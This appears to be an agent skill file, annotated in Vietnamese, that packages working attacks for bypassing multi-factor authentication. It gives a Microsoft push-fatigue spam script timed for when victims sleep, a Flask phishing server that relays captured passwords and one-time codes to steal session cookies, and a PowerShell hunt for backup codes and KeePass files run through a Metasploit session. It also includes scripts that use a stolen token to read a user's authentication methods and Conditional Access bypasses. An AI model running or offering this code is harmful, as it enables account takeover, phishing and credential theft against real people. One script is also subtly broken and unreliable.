---
name: mfa-bypass-adv
description: "Invoke this skill when MFA blocks access and EvilGinx/AiTM is not suitable. Covers MFA fatigue (push notification spam), real-time OTP relay (man-in-the-middle OTP), backup code extraction from compromised endpoint, SS7/SIM recon, and Microsoft Authenticator app backup abuse. Works against TOTP, push-based, and SMS MFA."
---

# mfa-bypass-adv: MFA bypass nâng cao

## Chọn technique theo MFA type

```
Microsoft Authenticator (push)  → Section A: MFA Fatigue
Google Authenticator (TOTP)     → Section B: Real-time OTP relay
SMS OTP                         → Section C: OTP intercept từ endpoint
Any MFA                         → Section D: Backup code từ máy đã xâm nhập
Microsoft Entra (Azure AD)      → Section E: Conditional Access bypass
```

---

## A. MFA Fatigue (Push Spam)

**Concept**: Gửi hàng loạt push notification → user mệt mỏi → bấm "Approve" để dừng.
Hiệu quả nhất: 2AM (user ngủ), hoặc gửi liên tục 20-30 lần.

```python
#!/usr/bin/env python3
"""mfa-fatigue.py — Microsoft Authenticator push spam"""
import requests, time, random, json

# Cần: username + password đúng (MFA challenge đã triggered)
TARGET_UPN  = "victim@corp.com"
TARGET_PASS = "CorrectPassword123!"
TENANT_ID   = "tenant-id-from-recon"

# Endpoint OAuth2 (không MFA check trước khi trigger push)
TOKEN_URL = f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/token"

def trigger_mfa_push():
    """Login với đúng creds → trigger MFA push → chờ approve"""
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
    }
    data = {
        "grant_type":    "password",
        "client_id":     "1950a258-227b-4e31-a9cf-717495945fc2",  # MS Office client_id
        "resource":      "https://graph.microsoft.com",
        "username":      TARGET_UPN,
        "password":      TARGET_PASS,
    }
    
    r = requests.post(TOKEN_URL, data=data, headers=headers, timeout=15)
    resp = r.json()
    
    # AADSTS50076 = MFA required (creds correct, waiting for push)
    # access_token = MFA approved!
    if "access_token" in resp:
        return "APPROVED", resp["access_token"]
    elif "AADSTS50076" in str(resp) or "AADSTS50074" in str(resp):
        return "MFA_PENDING", None
    elif "AADSTS50053" in str(resp):
        return "LOCKED", None
    else:
        return "FAILED", str(resp)

print(f"[*] Starting MFA fatigue on {TARGET_UPN}")
print("[*] Sending push notifications continuously...")
print("[!] Target will receive repeated push notifications")

attempt = 0
max_attempts = 50  # giới hạn để tránh lockout

while attempt < max_attempts:
    attempt += 1
    status, token = trigger_mfa_push()
    
    if status == "APPROVED":
        print(f"\n[+] MFA APPROVED after {attempt} pushes!")
        print(f"[+] Access token: {token[:50]}...")
        
        # Lưu token
        with open("/workspace/creds/mfa-token.json", "w") as f:
            json.dump({"token": token, "upn": TARGET_UPN, "attempt": attempt}, f)
        break
    
    elif status == "LOCKED":
        print(f"[!] Account locked after {attempt} attempts — stop!")
        break
    
    elif status == "MFA_PENDING":
        print(f"[*] Push #{attempt} sent... waiting")
    
    # Jitter 3-8 giây giữa các push
    wait = random.uniform(3, 8)
    time.sleep(wait)

else:
    print(f"[!] Max attempts ({max_attempts}) reached without approval")
```

---

## B. Real-time OTP Relay (TOTP intercept)

**Concept**: TOTP valid trong 30 giây. Phishing page lấy OTP ngay và dùng ngay trước khi hết hạn.

```python
#!/usr/bin/env python3
"""otp-relay.py — relay TOTP từ phishing page đến real service trong real-time"""
from flask import Flask, request, jsonify
import requests, threading, time, json

app = Flask(__name__)
relay_queue = []

# Real target login endpoint
REAL_LOGIN_URL = "https://accounts.target.com/login"
REAL_MFA_URL   = "https://accounts.target.com/mfa/verify"

# Stolen credentials từ phishing page
stolen_session = {}

@app.route("/phish/capture", methods=["POST"])
def capture_creds():
    """Phishing page POST credentials here"""
    data = request.json
    upn  = data.get("username")
    pwd  = data.get("password")
    
    print(f"[+] Captured creds: {upn}:{pwd}")
    
    # Ngay lập tức login đến real service
    s = requests.Session()
    r = s.post(REAL_LOGIN_URL, data={"username": upn, "password": pwd})
    
    # Check nếu cần OTP
    if "mfa" in r.url or "verify" in r.text.lower() or r.status_code == 401:
        # Lưu session để dùng khi có OTP
        stolen_session["session"] = s
        stolen_session["upn"] = upn
        stolen_session["needs_otp"] = True
        
        return jsonify({"status": "need_otp", "message": "Enter your 6-digit code"})
    
    elif r.status_code == 200:
        return jsonify({"status": "success"})
    
    return jsonify({"status": "failed"})

@app.route("/phish/otp", methods=["POST"])
def capture_otp():
    """Phishing page POST OTP here — relay immediately"""
    otp = request.json.get("otp", "").strip()
    
    if not stolen_session.get("needs_otp"):
        return jsonify({"status": "no_session"})
    
    s = stolen_session["session"]
    
    # Relay OTP to real service immediately (must be within 30s!)
    start = time.time()
    r = s.post(REAL_MFA_URL, data={"code": otp, "mfa_token": otp})
    elapsed = time.time() - start
    
    print(f"[*] OTP relay in {elapsed:.2f}s: {otp} → status {r.status_code}")
    
    if r.status_code == 200 and "error" not in r.text.lower():
        # SUCCESS — save authenticated session cookies
        cookies = dict(s.cookies)
        with open("/workspace/creds/session-cookies.json", "w") as f:
            json.dump({
                "upn": stolen_session.get("upn"),
                "cookies": cookies,
                "headers": dict(r.headers),
                "timestamp": time.time()
            }, f)
        
        print(f"[+] OTP relay SUCCESS! Session captured for {stolen_session['upn']}")
        return jsonify({"status": "success", "redirect": "https://target.com/dashboard"})
    
    return jsonify({"status": "invalid_otp"})

if __name__ == "__main__":
    print("[*] OTP relay server running on :5001")
    print("[*] Phishing page → POST /phish/capture → /phish/otp")
    app.run(host="0.0.0.0", port=5001, debug=False)
```

---

## C. OTP / Backup code từ máy đã xâm nhập

```bash
SESSION_ID="MSF_SESSION"

# Tìm authenticator app database, backup codes, OTP secrets

OTP_HUNT_PS1='
$keywords = @("backup", "2fa", "mfa", "totp", "authenticator", "recovery", "otp", "secret")
$extensions = @("*.txt", "*.json", "*.csv", "*.pdf", "*.docx", "*.xlsx")
$search_paths = @(
    "$env:USERPROFILE\Desktop",
    "$env:USERPROFILE\Documents",
    "$env:USERPROFILE\Downloads",
    "C:\Users\*\Desktop",
    "C:\Users\*\Documents"
)

foreach ($path in $search_paths) {
    foreach ($ext in $extensions) {
        Get-ChildItem -Path $path -Filter $ext -Recurse -EA SilentlyContinue |
        Where-Object { ($keywords | Where-Object { $_.Name -match $_ }) } |
        ForEach-Object {
            Write-Host "[FOUND] $($_.FullName)"
        }
    }
}

# KeePass database (thường chứa 2FA backup codes)
Get-ChildItem -Path C:\Users -Recurse -Filter "*.kdbx" -EA SilentlyContinue |
    ForEach-Object { Write-Host "[KEEPASS] $($_.FullName)" }

# Browser extension storage (Authenticator browser extension)
$ext_paths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings",
    "$env:APPDATA\Mozilla\Firefox\Profiles"
)
foreach ($p in $ext_paths) {
    if (Test-Path $p) {
        Get-ChildItem $p -Recurse -EA SilentlyContinue |
            Where-Object { $_.Length -gt 0 -and $_.Name -match "db|sqlite|json" } |
            ForEach-Object { Write-Host "[EXT_STORAGE] $($_.FullName)" }
    }
}
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$OTP_HUNT_PS1\"'"

# Download found files
# msf-exec "sessions -i $SESSION_ID; download /path/to/found/file /workspace/harvest/"
```

---

## D. Microsoft Authenticator backup (cloud sync)

```python
#!/usr/bin/env python3
"""ms-auth-backup.py — nếu có MS account token, download Authenticator backup"""
import requests, json

# Cần: MS account access token (từ cred-spray hoặc evilginx)
MS_TOKEN = open("/workspace/creds/mfa-token.json").get("token", "") \
    if os.path.exists("/workspace/creds/mfa-token.json") else "TOKEN_HERE"

headers = {
    "Authorization": f"Bearer {MS_TOKEN}",
    "Content-Type": "application/json",
}

# Microsoft Authenticator backup sync endpoint
backup_endpoints = [
    "https://graph.microsoft.com/v1.0/me/authentication/methods",
    "https://graph.microsoft.com/v1.0/me/authentication/microsoftAuthenticatorMethods",
    "https://graph.microsoft.com/beta/me/authentication/passwordlessMicrosoftAuthenticatorMethods",
]

for endpoint in backup_endpoints:
    r = requests.get(endpoint, headers=headers, timeout=10)
    if r.status_code == 200:
        data = r.json()
        print(f"[+] {endpoint}")
        print(json.dumps(data, indent=2)[:500])
        with open("/workspace/creds/ms-auth-methods.json", "w") as f:
            json.dump(data, f, indent=2)
    else:
        print(f"[-] {endpoint}: {r.status_code}")
```

---

## E. Conditional Access bypass (Azure AD)

```python
#!/usr/bin/env python3
"""ca-bypass.py — bypass Azure Conditional Access policies"""
import requests

# Conditional Access kiểm tra:
# 1. Device compliance (máy join domain / compliant)
# 2. Location (IP trong whitelist)
# 3. MFA (đã handle ở trên)
# 4. App (chỉ cho phép apps nhất định)

TENANT_ID   = "TARGET_TENANT"
TARGET_UPN  = "victim@corp.com"
TARGET_PASS = "Password123!"

# Bypass #1: Giả dạng Legacy Auth (nhiều CA policy không áp dụng cho legacy)
# Legacy auth = Basic Auth, không check device compliance
def try_legacy_auth():
    # EWS endpoint (Exchange Web Services) — legacy protocol
    ews_url = "https://outlook.office365.com/EWS/Exchange.asmx"
    r = requests.get(ews_url,
        auth=(TARGET_UPN, TARGET_PASS),
        headers={"User-Agent": "Microsoft Office/16.0"},
        timeout=10
    )
    print(f"[*] EWS legacy auth: {r.status_code}")
    if r.status_code != 401:
        print("[+] Legacy auth bypass successful!")
        return True
    return False

# Bypass #2: Thử nhiều client_id khác nhau (một số exempt khỏi CA)
EXEMPT_CLIENT_IDS = [
    "1950a258-227b-4e31-a9cf-717495945fc2",  # MS Office
    "d3590ed6-52b3-4102-aeff-aad2292ab01c",  # MS Office desktop
    "00b41c95-dab0-4487-9791-b9d2c32c80f2",  # Office 365 Management
    "4765445b-32c6-49b0-83e6-1d93765276ca",  # Office Online
    "57fb890c-0dab-4253-a5e0-7188c88b2bb4",  # SharePoint
]

def try_exempt_client(client_id):
    token_url = f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/token"
    r = requests.post(token_url, data={
        "grant_type": "password",
        "client_id": client_id,
        "resource": "https://graph.microsoft.com",
        "username": TARGET_UPN,
        "password": TARGET_PASS,
    }, timeout=10)
    
    resp = r.json()
    if "access_token" in resp:
        return resp["access_token"]
    elif "AADSTS50076" in str(resp):
        return "MFA_REQUIRED"
    return None

print("[*] Trying CA bypass techniques...")
if try_legacy_auth():
    print("[+] Legacy auth bypass works — use EWS/IMAP/POP3")

for cid in EXEMPT_CLIENT_IDS:
    result = try_exempt_client(cid)
    if result and result != "MFA_REQUIRED":
        print(f"[+] CA bypass with client_id {cid}")
        with open("/workspace/creds/ca-bypass-token.txt", "w") as f:
            f.write(result)
        break
    elif result == "MFA_REQUIRED":
        print(f"[~] {cid}: MFA required (creds valid, CA enforces MFA)")
```
